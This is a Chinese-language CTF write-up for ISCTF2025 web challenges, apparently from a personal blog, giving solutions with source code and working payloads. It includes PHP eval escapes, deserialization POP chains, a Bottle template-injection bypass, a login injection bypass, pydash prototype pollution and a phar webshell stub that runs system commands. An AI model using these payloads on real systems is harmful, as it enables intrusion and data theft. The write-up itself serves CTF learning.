---
title: ISCTF2025
author: Rufeii
blog_name: Rufeii
blog_url: https://rufeii.github.io/
source_url: https://rufeii.github.io/2025/12/09/ISCTF2025
published_at: '2025-12-09'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: CVE-2024-12233直接上网搜cve/RCE1.md 在主线 ·LamentXU123/cve — cve/RCE1.md at main · LamentXU123/cve拿来直接打就行 很明显就是一个无参数rce，利用getdefinedvars()进行逃逸
  php的反序列化直接打 给出源码 bottle框...
license: 版权归原作者所有
content_hash: sha256:27bbf380be0d44a4007fc915dae091ad3a5ee90c0e7e40c8482039cd02a46d77
---

> **原文标题**：ISCTF2025
> **作者 / 博客**：Rufeii（[Rufeii](https://rufeii.github.io/)）
> **原文链接**：<https://rufeii.github.io/2025/12/09/ISCTF2025>
> **发布日期**：2025-12-09 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## b@by n0t1ce b0ard

`CVE-2024-12233`直接上网搜[cve/RCE1.md 在主线 ·LamentXU123/cve — cve/RCE1.md at main · LamentXU123/cve](https://github.com/LamentXU123/cve/blob/main/RCE1.md)拿来直接打就行

## ezrce

```php
<?php
highlight_file(__FILE__);

if(isset($_GET['code'])){
    $code = $_GET['code'];
    if (preg_match('/^[A-Za-z\(\)_;]+$/', $code)) {
        eval($code);
    }else{
        die('师傅，你想拿flag？');
    }
}
```

很明显就是一个无参数rce，利用`get_defined_vars()`进行逃逸

```tex
?code=eval(end(current(get_defined_vars())));&b=system('tac /f*');
```

## 来签个到吧

php的反序列化直接打

```php
<?php
class FileLogger { public $logfile; public $content; }
class ShitMountant { public $url; public $logger; }

$payload = new ShitMountant();
$payload->url = "file:///flag";
$logger = new FileLogger();
// 显式设置一个非空的、合法的 logfile 路径
$logger->logfile = "/tmp/notehub.log";
$logger->content = "";

$payload->logger = $logger;

echo serialize($payload);
?>
```

```tex
POST:shark=blueshark:O:12:"ShitMountant":2:{s:3:"url";s:12:"file:///flag";s:6:"logger";O:10:"FileLogger":2:{s:7:"logfile";s:16:"/tmp/notehub.log";s:7:"content";s:0:"";}}

api.php?id=1
```

## 难过的bottle

给出源码

```python
from bottle import route, run, template, post, request, static_file, error
import os
import zipfile
import hashlib
import time
import shutil

# hint: flag is in /flag

UPLOAD_DIR = 'uploads'
os.makedirs(UPLOAD_DIR, exist_ok=True)
MAX_FILE_SIZE = 1 * 1024 * 1024  # 1MB

BLACKLIST = ["b","c","d","e","h","i","j","k","m","n","o","p","q","r","s","t","u","v","w","x","y","z","%",";",",","<",">",":","?"]

def contains_blacklist(content):
    """检查内容是否包含黑名单中的关键词（不区分大小写）"""
    content = content.lower()
    return any(black_word in content for black_word in BLACKLIST)

def safe_extract_zip(zip_path, extract_dir):
    """安全解压ZIP文件（防止路径遍历攻击）"""
    with zipfile.ZipFile(zip_path, 'r') as zf:
        for member in zf.infolist():
            member_path = os.path.realpath(os.path.join(extract_dir, member.filename))
            if not member_path.startswith(os.path.realpath(extract_dir)):
                raise ValueError("非法文件路径: 路径遍历攻击检测")

            zf.extract(member, extract_dir)

@route('/')
def index():
    """首页"""
    return '''
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>ZIP文件查看器</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
</head>
<body>
    <div class="header text-center">
        <div class="container">
            <h1 class="display-4 fw-bold">📦 ZIP文件查看器</h1>
            <p class="lead">安全地上传和查看ZIP文件内容</p>
        </div>
    </div>
    <div class="container">
        <div class="row justify-content-center" id="index-page">
            <div class="col-md-8 text-center">
                <div class="card">
                    <div class="card-body p-5">
                        <div class="emoji-icon">📤</div>
                        <h2 class="card-title">轻松查看ZIP文件内容</h2>
                        <p class="card-text">上传ZIP文件并安全地查看其中的内容，无需解压到本地设备</p>
                        <div class="mt-4">
                            <a href="/upload" class="btn btn-primary btn-lg px-4 me-3">
                                📁 上传ZIP文件
                            </a>
                            <a href="#features" class="btn btn-outline-secondary btn-lg px-4">
                                ℹ️ 了解更多
                            </a>
                        </div>
                    </div>
                </div>
            </div>
        </div>
        <div class="row mt-5" id="features">
            <div class="col-md-4 mb-4">
                <div class="card h-100">
                    <div class="card-body text-center p-4">
                        <div class="emoji-icon">🛡️</div>
                        <h4>安全检测</h4>
                        <p>系统会自动检测上传文件，防止路径遍历攻击和恶意内容</p>
                    </div>
                </div>
            </div>
            <div class="col-md-4 mb-4">
                <div class="card h-100">
                    <div class="card-body text-center p-4">
                        <div class="emoji-icon">📄</div>
                        <h4>内容预览</h4>
                        <p>直接在线查看ZIP文件中的文本内容，无需下载</p>
                    </div>
                </div>
            </div>
            <div class="col-md-4 mb-4">
                <div class="card h-100">
                    <div class="card-body text-center p-4">
                        <div class="emoji-icon">⚡</div>
                        <h4>快速处理</h4>
                        <p>高效处理小于1MB的ZIP文件，快速获取内容</p>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
</body>
</html>
    '''

@route('/upload')
def upload_page():
    """上传页面"""
    return '''
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>上传ZIP文件</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
</head>
<body>
    <div class="header text-center">
        <div class="container">
            <h1 class="display-4 fw-bold">📦 ZIP文件查看器</h1>
            <p class="lead">安全地上传和查看ZIP文件内容</p>
        </div>
    </div>
    <div class="container mt-4">
        <div class="row justify-content-center">
            <div class="col-md-8">
                <div class="card">
                    <div class="card-header bg-primary text-white">
                        <h4 class="mb-0">📤 上传ZIP文件</h4>
                    </div>
                    <div class="card-body">
                        <form action="/upload" method="post" enctype="multipart/form-data" class="upload-form">
                            <div class="mb-3">
                                <label for="fileInput" class="form-label">选择ZIP文件（最大1MB）</label>
                                <input class="form-control" type="file" name="file" id="fileInput" accept=".zip" required>
                                <div class="form-text">仅支持.zip格式的文件，且文件大小不超过1MB</div>
                            </div>
                            <button type="submit" class="btn btn-primary w-100">
                                📤 上传文件
                            </button>
                        </form>
                    </div>
                </div>
                <div class="text-center mt-4">
                    <a href="/" class="btn btn-outline-secondary">
                        ↩️ 返回首页
                    </a>
                </div>
            </div>
        </div>
    </div>
    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
</body>
</html>
    '''

@post('/upload')
def upload():
    """处理文件上传"""
    zip_file = request.files.get('file')
    if not zip_file or not zip_file.filename.endswith('.zip'):
        return '请上传有效的ZIP文件'

    zip_file.file.seek(0, 2)
    file_size = zip_file.file.tell()
    zip_file.file.seek(0)

    if file_size > MAX_FILE_SIZE:
        return f'文件大小超过限制({MAX_FILE_SIZE/1024/1024}MB)'

    timestamp = str(time.time())
    unique_str = zip_file.filename + timestamp
    dir_hash = hashlib.md5(unique_str.encode()).hexdigest()
    extract_dir = os.path.join(UPLOAD_DIR, dir_hash)
    os.makedirs(extract_dir, exist_ok=True)

    zip_path = os.path.join(extract_dir, 'uploaded.zip')
    zip_file.save(zip_path)

    try:
        safe_extract_zip(zip_path, extract_dir)
    except (zipfile.BadZipFile, ValueError) as e:
        shutil.rmtree(extract_dir)
        return f'处理ZIP文件时出错: {str(e)}'

    files = [f for f in os.listdir(extract_dir) if f != 'uploaded.zip']

    return template('''
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>上传成功</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
</head>
<body>
    <div class="header text-center">
        <div class="container">
            <h1 class="display-4 fw-bold">📦 ZIP文件查看器</h1>
            <p class="lead">安全地上传和查看ZIP文件内容</p>
        </div>
    </div>

    <div class="container mt-4">
        <div class="row justify-content-center">
            <div class="col-md-8">
                <div class="card">
                    <div class="card-header bg-success text-white">
                        <h4 class="mb-0">✅ 上传成功!</h4>
                    </div>
                    <div class="card-body">
                        <div class="alert alert-success" role="alert">
                            ✅ 文件已成功上传并解压
                        </div>

                        <h5>文件列表:</h5>
                        <ul class="list-group mb-4">
                            % for file in files:
                            <li class="list-group-item d-flex justify-content-between align-items-center">
                                <span>📄 {{file}}</span>
                                <a href="/view/{{dir_hash}}/{{file}}" class="btn btn-sm btn-outline-primary">
                                    查看
                                </a>
                            </li>
                            % end
                        </ul>

                        % if files:
                        <div class="d-grid gap-2">
                            <a href="/view/{{dir_hash}}/{{files[0]}}" class="btn btn-primary">
                                👀 查看第一个文件
                            </a>
                        </div>
                        % end
                    </div>
                </div>

                <div class="text-center mt-4">
                    <a href="/upload" class="btn btn-outline-primary me-2">
                        ➕ 上传另一个文件
                    </a>
                    <a href="/" class="btn btn-outline-secondary">
                        🏠 返回首页
                    </a>
                </div>
            </div>
        </div>
    </div>

    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
</body>
</html>
    ''', dir_hash=dir_hash, files=files)

@route('/view/<dir_hash>/<filename:path>')
def view_file(dir_hash, filename):
    file_path = os.path.join(UPLOAD_DIR, dir_hash, filename)

    if not os.path.exists(file_path):
        return "文件不存在"

    if not os.path.isfile(file_path):
        return "请求的路径不是文件"

    real_path = os.path.realpath(file_path)
    if not real_path.startswith(os.path.realpath(UPLOAD_DIR)):
        return "非法访问尝试"

    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            content = f.read()
    except:
        try:
            with open(file_path, 'r', encoding='latin-1') as f:
                content = f.read()
        except:
            return "无法读取文件内容（可能是二进制文件）"

    if contains_blacklist(content):
        return "文件内容包含不允许的关键词"

    try:
        return template(content)
    except Exception as e:
        return f"渲染错误: {str(e)}"

@route('/static/<filename:path>')
def serve_static(filename):
    """静态文件服务"""
    return static_file(filename, root='static')

@error(404)
def error404(error):
    return "讨厌啦不是说好只看看不摸的吗"

@error(500)
def error500(error):
    return "不要透进来啊啊啊啊"

if __name__ == '__main__':
    os.makedirs('static', exist_ok=True)

    #原神，启动!
    run(host='0.0.0.0', port=5000, debug=False)
```

bottle框架下的ssti斜体字直接绕过

```tex
{{ℴ𝓅ℯ𝓃('/flag').𝓇ℯa𝒹()}}
```

## flag到底在哪

/robots.txt得到/admin/login.php，然后是一个登录框

![image-20251202214820781](./images/01.webp)

这里有个hint，还以为是弱口令，没跑出来！sql注入也测不出来！后面放了个hint

```tex
小蓝鲨说账户必须是admin哦，不要在用户名上做尝试啦! 如果要使用逻辑运算符请使用大写
```

```php
<?php
session_start();

// 如果已经登录，直接跳转到 upload.php
if (isset($_SESSION['loggedin']) && $_SESSION['loggedin'] === true) {
    header("Location: upload.php");
    exit;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = $_POST['username'] ?? '';
    $password = $_POST['password'] ?? '';

    if ($username === 'admin' && strpos($password, "' OR '1'='1") !== false) {
        $_SESSION['loggedin'] = true;
        header("Location: /upload.php");
        exit;
    } else {
        $error = "❌ 用户名或密码错误";
    }
}
?>
```

自己看吧，我也不好说什么了，一个登录框没有带入数据库，个人感觉不是很好这里，估计是想考万能密码

`SELECT * FROM users WHERE username = 'admin' AND password = '[用户输入的密码]'`

然后拼接上去，但是它这考的不太行，万能密码又不是只能那样用，如果sql语句长这样我肯定可以在用户那里就能用啊！登录上去就是无任何过滤的webshell上传，之后拿flag就行！

## Who am I

抓包具体那个包自己去试一试，反正这是信息收集的一部分，我也懒的再去做一遍了，然后改了个参数type=0，越权到管理员，拿到源码

```python
from flask import Flask,request,render_template,redirect,url_for
import json
import pydash

app=Flask(__name__)

database={}
data_index=0
name=''

@app.route('/',methods=['GET'])
def index():
    return render_template('login.html')

@app.route('/register',methods=['GET'])
def register():
    return render_template('register.html')

@app.route('/registerV2',methods=['POST'])
def registerV2():
    username=request.form['username']
    password=request.form['password']
    password2=request.form['password2']
    if password!=password2:
        return '''
        <script>
        alert('前后密码不一致，请确认后重新输入。');
        window.location.href='/register';
        </script>
        '''
    else:
        global data_index
        data_index+=1
        database[data_index]=username
        database[username]=password
        return redirect(url_for('index'))

@app.route('/user_dashboard',methods=['GET'])
def user_dashboard():
    return render_template('dashboard.html')

@app.route('/272e1739b89da32e983970ece1a086bd',methods=['GET'])
def A272e1739b89da32e983970ece1a086bd():
    return render_template('admin.html')

@app.route('/operate',methods=['GET'])
def operate():
    username=request.args.get('username')
    password=request.args.get('password')
    confirm_password=request.args.get('confirm_password')
    if username in globals() and "old" not in password:
        Username=globals()[username]
        try:
            pydash.set_(Username,password,confirm_password)
            return "oprate success"
        except:
            return "oprate failed"
    else:
        return "oprate failed"

@app.route('/user/name',methods=['POST'])
def name():
    return {'username':user}

def logout():
    return redirect(url_for('index'))

@app.route('/reset',methods=['POST'])
def reset():
    old_password=request.form['old_password']
    new_password=request.form['new_password']
    if user in database and database[user] == old_password:
        database[user]=new_password
        return '''
        <script>
        alert('密码修改成功，请重新登录。');
        window.location.href='/';
        </script>
        '''
    else:
        return '''
        <script>
        alert('密码修改失败，请确认旧密码是否正确。');
        window.location.href='/user_dashboard';
        </script>
        '''

@app.route('/impression',methods=['GET'])
def impression():
    point=request.args.get('point')
    if len(point) > 5:
        return "Invalid request"
    List=["{","}",".","%","<",">","_"]
    for i in point:
        if i in List:
            return "Invalid request"
    return render_template(point)

@app.route('/login',methods=['POST'])
def login():
    username=request.form['username']
    password=request.form['password']
    type=request.form['type']
    if username in database and database[username] != password:
        return '''
        <script>
        alert('用户名或密码错误请重新输入。');
        window.location.href='/';
        </script>
        '''
    elif username not in database:
        return '''
        <script>
        alert('用户名或密码错误请重新输入。');
        window.location.href='/';
        </script>
        '''
    else:
        global name
        name=username
        if int(type)==1:
            return redirect(url_for('user_dashboard'))
        elif int(type)==0:
            return redirect(url_for('A272e1739b89da32e983970ece1a086bd'))

if __name__=='__main__':
    app.run(host='0.0.0.0',port=8080,debug=False)
```

关键部分

```python
@app.route('/operate',methods=['GET'])
def operate():
    username=request.args.get('username')
    password=request.args.get('password')
    confirm_password=request.args.get('confirm_password')
    if username in globals() and "old" not in password:
        Username=globals()[username]
        try:
            pydash.set_(Username,password,confirm_password)
            return "oprate success"
        except:
            return "oprate failed"
    else:
        return "oprate failed"

@app.route('/impression',methods=['GET'])
def impression():
    point=request.args.get('point')
    if len(point) > 5:
        return "Invalid request"
    List=["{","}",".","%","<",">","_"]
    for i in point:
        if i in List:
            return "Invalid request"
    return render_template(point)
```

这里肯定是无法直接ssti的，于是转向/oprate，这里就是`pydash.set_`的一个原型链污染

[Pydash中的原型链污染 - Rycarls little blog](https://rycarl.cn/index.php/2025/05/08/pydash%E4%B8%AD%E7%9A%84%E5%8E%9F%E5%9E%8B%E9%93%BE%E6%B1%A1%E6%9F%93/)

但是`username in globals()`头子必须是在这个里面，`globals()` 是 Python 内置的一个函数，它返回一个表示当前全局符号表的字典！这里可以是app，一开是想去污染静态目录，但是`old`不能用，然后我们这里可以去污染默认渲染路径

```txt
/operate?username=app&password=jinja_loader.searchpath&confirm_password=/
/impression?point=flag
```

就直接去/下去渲染flag文件，拿到flag

## Bypass

给出源码

```php
<?php
class FLAG
{
    private $a;
    protected $b;
    public function __construct($a, $b)
        {
            $this->a = $a;
            $this->b = $b;
            $this->check($a,$b);
            eval($a.$b);
        }
    public function __destruct(){
            $a = (string)$this->a;
            $b = (string)$this->b;
            if ($this->check($a,$b)){
                $a("", $b);
            }
            else{
                echo "Try again!";
            }
        }
    private function check($a, $b) {
        $blocked_a = ['eval', 'dl', 'ls', 'p', 'escape', 'er', 'str', 'cat', 'flag', 'file', 'ay', 'or', 'ftp', 'dict', '\.\.', 'h', 'w', 'exec', 's', 'open'];
        $blocked_b = ['find', 'filter', 'c', 'pa', 'proc', 'dir', 'regexp', 'n', 'alter', 'load', 'grep', 'o', 'file', 't', 'w', 'insert', 'sort', 'h', 'sy', '\.\.', 'array', 'sh', 'touch', 'e', 'php', 'f'];

        $pattern_a = '/' . implode('|', array_map('preg_quote', $blocked_a, ['/'])) . '/i';
        $pattern_b = '/' . implode('|', array_map('preg_quote', $blocked_b, ['/'])) . '/i';

        if (preg_match($pattern_a, $a) || preg_match($pattern_b, $b)) {
            return false;
        }
        return true;
    }
}

if (isset($_GET['exp'])) {
    $p = unserialize($_GET['exp']);
    var_dump($p);
}else{
    highlight_file("index.php");
}
```

应该是改编BUGKU-web的unserialize-Noteasy，基本上就多了些过滤。

主要是这个玩意$a(“”,$b);你得找一个函数接受第一个参数为空的，这里利用create_function的特性（[PHP代码审计之create_function()函数 - My_Dreams - 博客园](https://www.cnblogs.com/zzjdbk/p/12980483.html)）

函数的第一个参数为变量声明，第二个参数为执行代码部分！

```php
create_function('', $b);本质上是创建并调用了一个匿名函数：
function lambda_1(){
    $b;
}
```

那么这里b可控的话，我们就可以考虑闭合逃逸，b的话用var_dump(`/bi?/?a? /?lag`);

exp：

```php
<?php
class FLAG
{
    private $a;
    protected $b;
    public function __construct($a, $b)
        {
            $this->a = $a;
            $this->b = $b;
        }
}
$a = new FLAG("create_function","2;}var_dump(`/bi?/?a? /?lag`);/*");
echo urlencode(serialize($a));
?>
```

## ezpop

```php
<?php
error_reporting(0);

class begin {
    public $var1;
    public $var2;

    function __construct($a)
    {
        $this->var1 = $a;
    }
    function __destruct() {
        echo $this->var1;
    }

    public function __toString() {
        $newFunc = $this->var2;
        return $newFunc();
    }
}

class starlord {
    public $var4;
    public $var5;
    public $arg1;

    public function __call($arg1, $arg2) {
        $function = $this->var4;
        return $function();
    }

    public function __get($arg1) {
        $this->var5->ll2('b2');
    }
}

class anna {
    public $var6;
    public $var7;

    public function __toString() {
        $long = @$this->var6->add();
        return $long;
    }

    public function __set($arg1, $arg2) {
        if ($this->var7->tt2) {
            echo "yamada yamada";
        }
    }
}

class eenndd {
    public $command;

    public function __get($arg1) {
        if (preg_match("/flag|system|tail|more|less|php|tac|cat|sort|shell|nl|sed|awk| /i", $this->command)){
            echo "nonono";
        }else {
            eval($this->command);
        }
    }
}

class flaag {
    public $var10;
    public $var11="1145141919810";

    public function __invoke() {
        if (md5(md5($this->var11)) == 666) {
            return $this->var10->hey;
        }
    }
}

if (isset($_POST['ISCTF'])) {
    unserialize($_POST["ISCTF"]);
}else {
    highlight_file(__FILE__);
}
```

第一点是md5(md5($this->var11)) == 666这个的爆破，因为是弱比较

```python
import hashlib
import random
import string

while True:
    # 随机生成一个字符串（你也可以固定一个前缀）
    s = ''.join(random.choices(string.ascii_letters + string.digits, k=10))

    h1 = hashlib.md5(s.encode()).hexdigest()
    h2 = hashlib.md5(h1.encode()).hexdigest()

    if h2.startswith("666"):
        print("FOUND!")
        print("var11 =", s)
        print("md5(var11) =", h1)
        print("md5(md5(var11)) =", h2)
        break
```

这题的exp还在，空格过滤用%09（记得把payload里面的空格换成%09）

```php
<?php
error_reporting(0);

class begin {
    public $var1;
    public $var2;
}

class eenndd {
    public $command;
}

class flaag {
    public $var10;
    public $var11="bBiksrJO45";
}
$a = new begin();
$b = new begin();
$c = new flaag();
$b -> var2 = $c;
$a -> var1 = $b;
$a -> var2 = $c;
$d = new eenndd();
$c -> var10 = $d;
$d -> command = "var_dump(`head /f*`);";
$x = serialize($a);
echo $x;
?>
```

第二点就是这里的$b也要给var2去赋值$c，一开始没有发现一直打不通，然后就没啥了

## include_upload

首先是一个文件上传，fuzz发现后缀只能是png，内容里面不能有<?和php（大小写都不行），其它马也试过解析不了，这里考虑用phar文件包含，include由于要包含的是文件头而不是压缩的文件包，所以这里不用伪协议也可以打

```php
<?php
highlight_file(__FILE__);error_reporting(0);$file = $_GET['file'];
if(isset($file) && strtolower(substr($file, -4)) == ".png"){
    include'./upload/' . basename($_GET['file']);
    exit;
}?>
```

basename只能返回文件名部分，所以目录穿越，伪协议都用不了

我们使用gz压缩一下phar文件，绕过文件上传的过滤，之后就可以包含了

```php
//生成phar文件
<?php
class Hello{
    public $name='rufeii';
}
@unlink("phar.phar");
$phar=new Phar("phar.phar");
$phar->startBuffering();     //开缓冲
$phar->setStub("GIF89a<?php system('tac /f*'); __HALT_COMPILER();?>");
$o=new Hello();
$phar->setMetadata($o);
$phar->addFromString("m.txt","aaaa");  //写入m.php
$phar->stopBuffering();      //关缓冲
?>

//gz命令压缩
gzip phar.phar
得到：phar.phar.gz
```

010打开

![image-20251209200652209](./images/02.webp)

直接改后缀上传即可，include的底层会去解压识别（[当include邂逅phar——DeadsecCTF2025 baby-web – fushulingのblog](https://fushuling.com/index.php/2025/07/30/%E5%BD%93include%E9%82%82%E9%80%85phar-deadsecctf2025-baby-web/)）
